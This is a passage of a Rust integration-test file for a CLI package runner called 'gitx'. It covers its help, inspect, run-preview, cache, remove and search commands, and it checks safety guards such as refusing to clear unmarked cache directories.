use std::{
    io::{Read, Write},
    net::TcpListener,
    thread,
};

use assert_cmd::Command;
use predicates::prelude::*;

#[test]
fn help_lists_primary_commands() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .arg("--help")
        .assert()
        .success()
        .stdout(predicate::str::contains("inspect"))
        .stdout(predicate::str::contains("run"))
        .stdout(predicate::str::contains("exec"))
        .stdout(predicate::str::contains("search"))
        .stdout(predicate::str::contains("update"))
        .stdout(predicate::str::contains("list"))
        .stdout(predicate::str::contains("remove"))
        .stdout(predicate::str::contains("cache"))
        .stdout(predicate::str::contains("doctor"))
        .stdout(predicate::str::contains("completion"))
        .stdout(predicate::str::contains("--color"))
        .stdout(predicate::str::contains("--verbose"))
        .stdout(predicate::str::contains("--progress"))
        .stdout(predicate::str::contains("npx").not());
}

#[test]
fn bare_command_shows_the_getting_started_help() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .assert()
        .success()
        .stdout(predicate::str::contains("Start here:"))
        .stdout(predicate::str::contains("github:owner/repo@v1.0.0"));
}

#[test]
fn inspect_local_manifest_human_output() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["inspect", "./fixtures/valid-node-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Source: ./fixtures/valid-node-tool",
        ))
        .stdout(predicate::str::contains("Runtime: node"))
        .stdout(predicate::str::contains("Entrypoint: src/main.js"))
        .stdout(predicate::str::contains("env: GITHUB_TOKEN"));
}

#[test]
fn inspect_local_manifest_json_output() {
    let output = Command::cargo_bin("gitx")
        .unwrap()
        .args(["inspect", "./fixtures/valid-node-tool", "--format", "json"])
        .output()
        .unwrap();

    assert!(output.status.success());

    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

    assert_eq!(json["source"], "./fixtures/valid-node-tool");
    assert_eq!(json["schemaVersion"], 1);
    assert_eq!(json["sourceType"], "local");
    assert_eq!(json["toolName"], "repo-audit");
    assert_eq!(json["runtime"], "node");
    assert_eq!(json["entrypoint"], "src/main.js");
    assert_eq!(json["permissions"]["network"], true);
    assert_eq!(json["permissionEnforcement"], "none");
}

#[test]
fn verbose_steps_stay_on_stderr_when_inspect_emits_json() {
    let output = Command::cargo_bin("gitx")
        .unwrap()
        .args([
            "--verbose",
            "--color",
            "never",
            "inspect",
            "./fixtures/minimal-tool",
            "--format",
            "json",
        ])
        .output()
        .unwrap();

    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["toolName"], "minimal");
    assert!(!String::from_utf8_lossy(&output.stdout).contains("\u{1b}"));
    assert!(String::from_utf8_lossy(&output.stderr).contains(":: Inspecting"));
}

#[test]
fn inspect_json_schema_v1_matches_the_contract_fixture() {
    let output = Command::cargo_bin("gitx")
        .unwrap()
        .args(["inspect", "./fixtures/minimal-tool", "--format", "json"])
        .output()
        .unwrap();

    assert!(output.status.success());
    let mut actual: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    actual["manifestPath"] =
        serde_json::Value::String(actual["manifestPath"].as_str().unwrap().replace('\\', "/"));
    let expected: serde_json::Value =
        serde_json::from_str(include_str!("../fixtures/inspect-minimal-v1.json")).unwrap();

    assert_eq!(actual, expected);
}

#[test]
fn inspect_remote_ref_reports_unresolved_commit() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["inspect", "github:owner/repo@main"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Remote: https://github.com/owner/repo.git",
        ))
        .stdout(predicate::str::contains("Ref: main"))
        .stdout(predicate::str::contains("Commit: unresolved"));
}

#[test]
fn inspect_invalid_manifest_fails_cleanly() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["inspect", "./fixtures/invalid-missing-entry"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("missing required field `entry`"));
}

#[test]
fn cache_list_uses_gitx_cache_dir() {
    let cache_dir = tempfile::tempdir().unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache_dir.path())
        .args(["cache", "list"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Cache root:"))
        .stdout(predicate::str::contains("NPM exact versions: 0"));
}

#[test]
fn cache_remove_deletes_only_the_requested_package_record() {
    let cache = tempfile::tempdir().unwrap();
    mark_cache(cache.path());
    let tags = cache.path().join("npm/tags/demo.json");
    std::fs::create_dir_all(tags.parent().unwrap()).unwrap();
    std::fs::write(&tags, "keep no longer").unwrap();
    let sentinel = cache.path().join("sentinel");
    std::fs::write(&sentinel, "keep me").unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .args(["cache", "remove", "demo"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Removed cached tag pointers demo"));

    assert!(!tags.exists());
    assert_eq!(std::fs::read_to_string(sentinel).unwrap(), "keep me");
}

#[test]
fn cache_import_uses_an_exact_cached_record_without_network_access() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_metadata(
        cache.path(),
        "demo",
        "1.2.3",
        HELLO_INTEGRITY,
        &serde_json::json!({}),
    );
    let npm_content = cache
        .path()
        .join("npm/backend-cache/_cacache/content-v2/sha512/9b/71")
        .join(&HELLO_SHA512_HEX[4..]);
    std::fs::create_dir_all(npm_content.parent().unwrap()).unwrap();
    std::fs::write(&npm_content, b"hello").unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .args([
            "--progress",
            "always",
            "cache",
            "import",
            "demo@1.2.3",
            "--from",
            "npm",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("npm: imported"))
        // a 5-byte import finishes before the bar's first draw
        .stderr(predicate::str::contains("C---").not())
        .stderr(predicate::str::contains(
            "Importing cached package tarball complete: 5 B / 5 B",
        ));

    let imported = cache
        .path()
        .join("npm/tarballs")
        .join(format!("sha512-{HELLO_SHA512_HEX}.tgz"));
    assert_eq!(std::fs::read(imported).unwrap(), b"hello");
}

#[test]
fn doctor_reports_known_tools() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .arg("doctor")
        .assert()
        .success()
        .stdout(predicate::str::contains("GitX doctor:"))
        .stdout(predicate::str::contains("git"))
        .stdout(predicate::str::contains("node"))
        .stdout(predicate::str::contains("npm"))
        .stdout(predicate::str::contains("deno"));
}

#[test]
fn completion_command_generates_a_bash_script() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["completion", "bash"])
        .assert()
        .success()
        .stdout(predicate::str::contains("_gitx()"))
        .stdout(predicate::str::contains(
            "complete -F _gitx -o bashdefault -o default gitx",
        ));
}

#[test]
fn legacy_cli_syntax_is_rejected() {
    for args in [
        vec!["x", "demo"],
        vec!["pkg", "demo"],
        vec!["package", "demo"],
        vec!["check", "./fixtures/minimal-tool"],
        vec!["installed", "list"],
        vec!["uninstall", "demo"],
        vec!["toolchains"],
        vec!["completions", "bash"],
        vec!["npx", "demo"],
        vec!["bunx", "demo"],
        vec!["dlx", "demo"],
    ] {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command
            .args(args)
            .assert()
            .failure()
            .stderr(predicate::str::contains("unrecognized subcommand"));
    }
}

#[test]
fn legacy_flags_are_rejected() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["inspect", "./fixtures/minimal-tool", "--json"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--json'"));

    Command::cargo_bin("gitx")
        .unwrap()
        .args(["run", "./fixtures/minimal-tool", "--dry-run"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--dry-run'"));

    Command::cargo_bin("gitx")
        .unwrap()
        .args(["search", "demo", "--best"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--best'"));

    Command::cargo_bin("gitx")
        .unwrap()
        .args(["search", "demo", "--scope", "npm"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--scope'"));

    Command::cargo_bin("gitx")
        .unwrap()
        .args(["update", "demo", "--preview"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("unexpected argument '--preview'"));
}

#[test]
fn run_local_manifest_preview_shows_preflight() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args([
            "run",
            "./fixtures/minimal-tool",
            "--preview",
            "--",
            "--example",
        ])
        .assert()
        .success()
        .stderr(predicate::str::contains("GitX run preflight"))
        .stderr(predicate::str::contains("Tool: minimal"))
        .stderr(predicate::str::contains("Entrypoint: index.js"));
}

#[test]
fn preview_shortcut_shows_preflight() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["run", "./fixtures/minimal-tool", "-n"])
        .assert()
        .success()
        .stderr(predicate::str::contains("GitX run preflight"));
}

#[test]
fn preview_with_warnings_does_not_require_confirmation() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["run", "./fixtures/valid-node-tool", "--preview"])
        .assert()
        .success()
        .stderr(predicate::str::contains("Risk: medium"))
        .stderr(predicate::str::contains("Run? [y/N]").not());
}

#[test]
fn warned_run_requires_yes_when_stdin_is_not_interactive() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["run", "./fixtures/valid-node-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "refusing to run without confirmation; pass --yes",
        ));
}

#[test]
fn list_uses_gitx_home() {
    let home = tempfile::tempdir().unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_HOME", home.path())
        .arg("list")
        .assert()
        .success()
        .stdout(predicate::str::contains("No tools installed."));
}

#[test]
fn a_corrupt_record_is_skipped_beside_a_healthy_one() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");
    std::fs::write(home.path().join("installed/broken.json"), "{ not json").unwrap();
    // records from before full commit pins could hold a short prefix
    std::fs::write(
        home.path().join("installed/oldtool.json"),
        r#"{"name":"oldtool","kind":"git","source":"github:o/r#abc1234","pinned":"github:o/r#abc1234","runtime":null,"integrity":null,"installedAt":1}"#,
    )
    .unwrap();
    let gitx = |args: &[&str]| {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command.env("GITX_HOME", home.path()).args(args);
        command
    };

    gitx(&["list"])
        .assert()
        .success()
        .stdout(predicate::str::contains("demo-tool"))
        .stdout(predicate::str::contains("oldtool").not())
        .stderr(predicate::str::contains("skipping install record"))
        .stderr(predicate::str::contains(
            "not an exact npm version or a full commit",
        ));
    gitx(&[
        "search",
        "demo",
        "--source",
        "installed",
        "--format",
        "json",
    ])
    .assert()
    .success()
    .stdout(predicate::str::contains("\"demo-tool\""));
}

#[cfg(unix)]
#[test]
fn remove_and_update_only_touch_shims_gitx_wrote() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", &demo_pin());
    let shim = home.path().join("bin/demo-tool");
    let gitx = |args: &[&str]| {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command
            .env("GITX_CACHE_DIR", cache.path())
            .env("GITX_HOME", home.path())
            .args(args);
        command
    };

    // a deleted shim is put back by update
    std::fs::remove_file(&shim).unwrap();
    gitx(&["update", "demo-tool"]).assert().success();
    assert!(shim.is_file());

    // a file gitx did not write survives remove
    std::fs::write(&shim, "#!/bin/sh\necho mine\n").unwrap();
    gitx(&["remove", "demo-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("GitX did not write it"));
    assert_eq!(
        std::fs::read_to_string(&shim).unwrap(),
        "#!/bin/sh\necho mine\n"
    );
}

#[test]
fn remove_missing_tool_fails_cleanly() {
    let home = tempfile::tempdir().unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_HOME", home.path())
        .args(["remove", "missing-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("`missing-tool` is not installed"));
}

#[test]
fn remove_rejects_path_like_names_without_touching_them() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().join("gitx-home");
    let victim = temp.path().join("victim");
    std::fs::write(&victim, "keep me").unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_HOME", &home)
        .args(["remove", victim.to_str().unwrap()])
        .assert()
        .failure()
        .stderr(predicate::str::contains("invalid installed tool name"));

    assert_eq!(std::fs::read_to_string(victim).unwrap(), "keep me");
}

#[test]
fn cache_clear_rejects_the_current_directory() {
    let temp = tempfile::tempdir().unwrap();
    let sentinel = temp.path().join("sentinel");
    std::fs::write(&sentinel, "keep me").unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .current_dir(temp.path())
        .env("GITX_CACHE_DIR", temp.path())
        .args(["cache", "clear"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("refusing unsafe cache root"));

    assert_eq!(std::fs::read_to_string(sentinel).unwrap(), "keep me");
}

#[test]
fn cache_clear_refuses_an_unmarked_directory() {
    let temp = tempfile::tempdir().unwrap();
    let sentinel = temp.path().join("sentinel");
    std::fs::write(&sentinel, "keep me").unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", temp.path())
        .args(["cache", "clear"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("valid GitX marker"));

    assert_eq!(std::fs::read_to_string(sentinel).unwrap(), "keep me");
}

#[test]
fn cache_clear_removes_a_marked_gitx_cache() {
    let temp = tempfile::tempdir().unwrap();
    mark_cache(temp.path());
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", temp.path())
        .args(["cache", "clear"])
        .assert()
        .success();

    assert!(!temp.path().exists());
}

#[test]
fn dangerous_script_override_requires_lifecycle_script_permission() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["exec", "demo", "--allow-dangerous-scripts", "--preview"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("--allow-scripts"));
}

#[test]
fn exec_requires_a_package_for_an_explicit_bin() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["exec", "--bin", "demo", "--preview"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "--bin requires at least one --package",
        ));
}

#[test]
fn search_limit_is_checked_before_network_access() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["search", "formatter", "--limit", "0"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "limit must be a whole number from 1 to 20",
        ));
}

#[test]
fn search_installed_scope_prints_a_pinned_next_command() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_HOME", home.path())
        .args(["search", "demo", "--source", "installed", "--select", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo-tool version unknown  [GitX install]",
        ))
        .stdout(predicate::str::contains(
            "origin: GitX managed install record on this device",
        ))
        .stdout(predicate::str::contains(
            "Run  gitx exec demo@1.2.3 -- <args>",
        ));
}

#[test]
fn installed_search_uses_record_metadata_for_matching_and_details() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");
    let record_path = home.path().join("installed/demo-tool.json");
    let mut record: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&record_path).unwrap()).unwrap();
    record["description"] = serde_json::json!("Team handbook formatter");
    record["homepage"] = serde_json::json!("https://example.test/demo");
    record["license"] = serde_json::json!("MIT");
    record["binaries"] = serde_json::json!(["demo", "demo-format"]);
    record["metadata"] = serde_json::json!({"repository": "acme/demo"});
    std::fs::write(&record_path, serde_json::to_vec_pretty(&record).unwrap()).unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_HOME", home.path())
        .args([
            "search",
            "handbook",
            "--source",
            "installed",
            "--details",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Description: Team handbook formatter",
        ))
        .stdout(predicate::str::contains(
            "Homepage: https://example.test/demo",
        ))
        .stdout(predicate::str::contains("License: MIT"))
        .stdout(predicate::str::contains("Binaries: demo, demo-format"))
        .stdout(predicate::str::contains("Metadata.repository: acme/demo"));
}

#[test]
fn search_cache_scope_uses_only_local_exact_version_records() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    mark_cache(cache.path());
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--source", "cache", "--select", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo 1.2.3  [GitX package cache]  ? unknown",
        ))
        .stdout(predicate::str::contains(
            "origin: GitX exact-version package metadata cache on this device",
        ))
        .stdout(predicate::str::contains(
            "Inspect  gitx inspect npm:demo@1.2.3",
        ));
}

#[test]
fn search_project_scope_finds_local_node_bins_without_network_access() {
    let project = tempfile::tempdir().unwrap();
    let bin = project.path().join("node_modules/.bin/demo-tool");
    std::fs::create_dir_all(bin.parent().unwrap()).unwrap();
    std::fs::write(&bin, "#!/bin/sh\nexit 0\n").unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args([
            "search",
            "demo",
            "--source",
            "project",
            "--project",
            project.path().to_str().unwrap(),
            "--select",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo-tool version unknown  [project bin]  ✓ compatible",
        ))
        .stdout(predicate::str::contains("origin: project directory"))
        .stdout(predicate::str::contains("-- <args>"));
}

#[test]
fn search_ranks_an_exact_match_that_sorts_after_the_limit() {
    let project = tempfile::tempdir().unwrap();
    let bins = project.path().join("node_modules/.bin");
    std::fs::create_dir_all(&bins).unwrap();
    for name in ["a-demo", "b-demo", "c-demo", "demo"] {
        std::fs::write(bins.join(name), "#!/bin/sh\nexit 0\n").unwrap();
    }

    let output = Command::cargo_bin("gitx")
        .unwrap()
        .args([
            "search",
            "demo",
            "--source",
            "project",
            "--project",
            project.path().to_str().unwrap(),
            "--limit",
            "1",
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success());
    let response: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let names: Vec<_> = response["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|result| result["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["demo"]);
}

#[test]
fn search_color_modes_keep_structured_output_script_safe() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    mark_cache(cache.path());

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["--color", "always", "search", "demo", "--source", "cache"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\x1b[1;35m::\x1b[0m"))
        .stdout(predicate::str::contains("[GitX package cache]"))
        .stdout(predicate::str::contains(
            "GitX exact-version package metadata cache on this device",
        ));

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--color", "never", "--source", "cache"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\x1b[").not())
        .stdout(predicate::str::contains(
            "demo 1.2.3  [GitX package cache]  ? unknown",
        ));
}

#[test]
fn search_json_is_never_colored() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    mark_cache(cache.path());

    let output = Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .args([
            "--color", "always", "search", "demo", "--source", "cache", "--format", "json",
        ])
        .output()
        .unwrap();

    assert!(output.status.success());
    assert!(!String::from_utf8_lossy(&output.stdout).contains("\x1b["));
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["results"][0]["name"], "demo");
}

#[test]
fn interactive_search_requires_a_terminal() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_HOME", home.path())
        .args(["search", "demo", "--source", "installed", "--interactive"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "--interactive requires a terminal; use --select <selection> in scripts",
        ));
}

#[test]
fn search_details_and_json_expose_metadata_without_network_access() {
    let cache = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    let record_path = cache.path().join("npm/versions/demo/1.2.3.json");
    let mut record: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&record_path).unwrap()).unwrap();
    record["metadata"]["homepage"] = serde_json::json!("https://example.test/demo");
    record["metadata"]["license"] = serde_json::json!("MIT");
    record["metadata"]["engines"] = serde_json::json!({"node": ">=20"});
    std::fs::write(&record_path, serde_json::to_vec_pretty(&record).unwrap()).unwrap();
    mark_cache(cache.path());

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--source", "cache", "--details", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Source: GitX package cache"))
        .stdout(predicate::str::contains("Compatibility on"))
        .stdout(predicate::str::contains(
            "Homepage: https://example.test/demo",
        ))
        .stdout(predicate::str::contains("License: MIT"))
        .stdout(predicate::str::contains("Requires: node >=20"))
        .stdout(predicate::str::contains(
            "Inspect: gitx inspect npm:demo@1.2.3",
        ));

    let output = Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["search", "demo", "--source", "cache", "--format", "json"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["schemaVersion"], 2);
    assert_eq!(json["results"][0]["name"], "demo");
    assert_eq!(
        json["results"][0]["origin"],
        "GitX exact-version package metadata cache on this device"
    );
    assert_eq!(json["results"][0]["compatibility"]["status"], "unknown");
    assert_eq!(json["results"][0]["homepage"], "https://example.test/demo");
    assert_eq!(
        json["results"][0]["compatibility"]["requirements"][0],
        "node >=20"
    );
}

#[test]
fn offline_search_skips_default_network_providers_but_keeps_local_results() {
    let home = tempfile::tempdir().unwrap();
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_HOME", home.path())
        .env("GITX_CACHE_DIR", home.path().join("cache"))
        .args(["search", "demo", "--offline"])
        .assert()
        .success()
        .stdout(predicate::str::contains("demo-tool"))
        .stdout(predicate::str::contains("offline mode skipped"));

    Command::cargo_bin("gitx")
        .unwrap()
        .args(["search", "demo", "--source", "npm", "--offline"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "--offline cannot search remote source",
        ));
}

#[test]
fn configured_file_catalog_is_searchable_offline_with_record_provenance() {
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join("catalogs.toml");
    let records = directory.path().join("company-tools.json");
    std::fs::write(
        &config,
        r#"version = 1

[[catalog]]
id = "company-tools"
label = "Company tool snapshot"
kind = "file"
path = "company-tools.json"
format = "json"
origin = "company mirror snapshot"
action = ["toolctl", "install", "{name}"]
"#,
    )
    .unwrap();
    std::fs::write(
        &records,
        r#"[{"name":"unmistakable-widget","version":"4.2.0","description":"internal widget","origin":"mirror revision 0123456","information":{"Owner":"Platform"}}]"#,
    )
    .unwrap();

    let output = Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CATALOG_CONFIG", &config)
        .args([
            "search",
            "unmistakable",
            "--source",
            "cache",
            "--catalog",
            "company-tools",
            "--offline",
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(output.status.success());

    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["catalogs"], serde_json::json!(["company-tools"]));
    assert_eq!(json["results"][0]["name"], "unmistakable-widget");
    assert_eq!(json["results"][0]["origin"], "mirror revision 0123456");
    assert_eq!(
        json["results"][0]["action"]["command"],
        "toolctl install unmistakable-widget"
    );
}

#[test]
fn offline_and_device_modes_refuse_configured_command_catalogs() {
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join("catalogs.toml");
    std::fs::write(
        &config,
        r#"version = 1

[[catalog]]
id = "network-index"
kind = "command"
command = ["this-command-must-not-run", "{query}"]
action = ["toolctl", "install", "{name}"]
"#,
    )
    .unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CATALOG_CONFIG", &config)
        .env("GITX_CACHE_DIR", directory.path().join("cache"))
        .args([
            "search",
            "anything",
            "--source",
            "cache",
            "--catalog",
            "network-index",
            "--offline",
        ])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "cannot be used with --offline or --device",
        ));
}

#[test]
fn configured_gitea_catalog_searches_the_instance_with_its_token() {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let address = listener.local_addr().unwrap();
    let server = thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let mut request = [0_u8; 4096];
        let read = stream.read(&mut request).unwrap();
        let body = r#"{"ok":true,"data":[{"full_name":"acme/tool","description":"","html_url":"http://forge.test:3080/acme/tool","default_branch":"main","updated_at":null,"stars_count":1,"forks_count":0,"language":"","archived":false}]}"#;
        write!(
            stream,
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        )
        .unwrap();
        String::from_utf8_lossy(&request[..read]).into_owned()
    });
    let directory = tempfile::tempdir().unwrap();
    let config = directory.path().join("catalogs.toml");
    std::fs::write(
        &config,
        format!(
            r#"version = 1

[[catalog]]
id = "home-forge"
label = "Home forge"
kind = "gitea"
url = "http://{address}/"
token_env = "HOME_FORGE_TOKEN"
"#
        ),
    )
    .unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CATALOG_CONFIG", &config)
        .env("HOME_FORGE_TOKEN", "fixture-token")
        .args([
            "search",
            "tool",
            "--source",
            "cache",
            "--catalog",
            "home-forge",
            "--details",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("Source: Home forge repository"))
        .stdout(predicate::str::contains(
            "Inspect: gitx inspect gitea:http://forge.test:3080/acme/tool@main",
        ))
        .stdout(predicate::str::contains("fixture-token").not());

    let request = server.join().unwrap();
    assert!(request.starts_with("GET /api/v1/repos/search?q=tool&limit="));
    assert!(
        request
            .to_ascii_lowercase()
            .contains("authorization: bearer fixture-token")
    );
}

#[test]
fn device_mode_rejects_mixed_remote_source_selection() {
    Command::cargo_bin("gitx")
        .unwrap()
        .args(["search", "anything", "--device", "--source", "npm"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("cannot be used with '--source"));
}

#[test]
fn search_help_exposes_device_and_catalog_controls() {
    Command::cargo_bin("gitx")
        .unwrap()
        .args(["search", "--help"])
        .assert()
        .success()
        .stdout(predicate::str::contains("--device"))
        .stdout(predicate::str::contains("device-only"))
        .stdout(predicate::str::contains("--catalog"))
        .stdout(predicate::str::contains("npm-global"))
        .stdout(predicate::str::contains("flatpak"));
}

#[cfg(windows)]
#[test]
fn windows_package_manager_shims_work_for_exec_and_global_search() {
    let project = tempfile::tempdir().unwrap();
    let cache_dir = project.path().join("cache");
    let bin = project.path().join("bin");
    std::fs::create_dir(&bin).unwrap();
    seed_cached_package(&cache_dir, "demo", "1.2.3");

    // npm ships a shell script with the same base name
    std::fs::write(bin.join("npm"), "#!/bin/sh\n").unwrap();
    std::fs::write(bin.join("npm.exe"), "").unwrap();
    std::fs::write(
        bin.join("npm.cmd"),
        concat!(
            "@echo off\r\n",
            "if \"%~1\"==\"--version\" goto version\r\n",
            "if \"%~1\"==\"config\" goto prefix\r\n",
            "if \"%~1\"==\"exec\" goto exec\r\n",
            "if \"%~1\"==\"ls\" goto list\r\n",
            "exit /b 1\r\n",
            ":version\r\necho 12.2.1\r\nexit /b 0\r\n",
            ":prefix\r\necho %GITX_TEST_PREFIX%\r\nexit /b 0\r\n",
            ":exec\r\necho npm shim ran\r\nexit /b 0\r\n",
            ":list\r\n",
            "echo {\"dependencies\":{\"demo\":{\"version\":\"1.2.3\"}}}\r\n",
            "exit /b 0\r\n",
        ),
    )
    .unwrap();
    std::fs::write(bin.join("pnpm.bat"), "@echo pnpm shim ran\r\n").unwrap();

    let gitx = || {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command
            .current_dir(project.path())
            .env("GITX_CACHE_DIR", &cache_dir)
            .env("GITX_TEST_PREFIX", project.path())
            .env("PATH", "bin");
        command
    };

    gitx()
        .env("PATHEXT", ".CMD;.EXE")
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--yes"])
        .assert()
        .success()
        .stdout(predicate::str::contains("npm shim ran"));
    gitx()
        .env_remove("PATHEXT")
        .args(["exec", "demo@1.2.3", "--backend", "pnpm", "--yes"])
        .assert()
        .success()
        .stdout(predicate::str::contains("pnpm shim ran"));
    gitx()
        .env("PATHEXT", ".CMD;.EXE")
        .args(["search", "demo", "--source", "npm-global", "--details", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Source: npm global package"));
}

#[test]
fn remote_catalog_adapters_return_provider_details_and_actions() {
    assert_remote_catalog_search(
        "github",
        "GITX_GITHUB_API",
        r#"{"items":[{"full_name":"acme/tool","description":"GitHub tool","html_url":"https://github.com/acme/tool","default_branch":"main","updated_at":"2026-08-20T12:00:00Z","stargazers_count":9,"forks_count":2,"language":"Rust","archived":false}]}"#,
        "Source: GitHub repository",
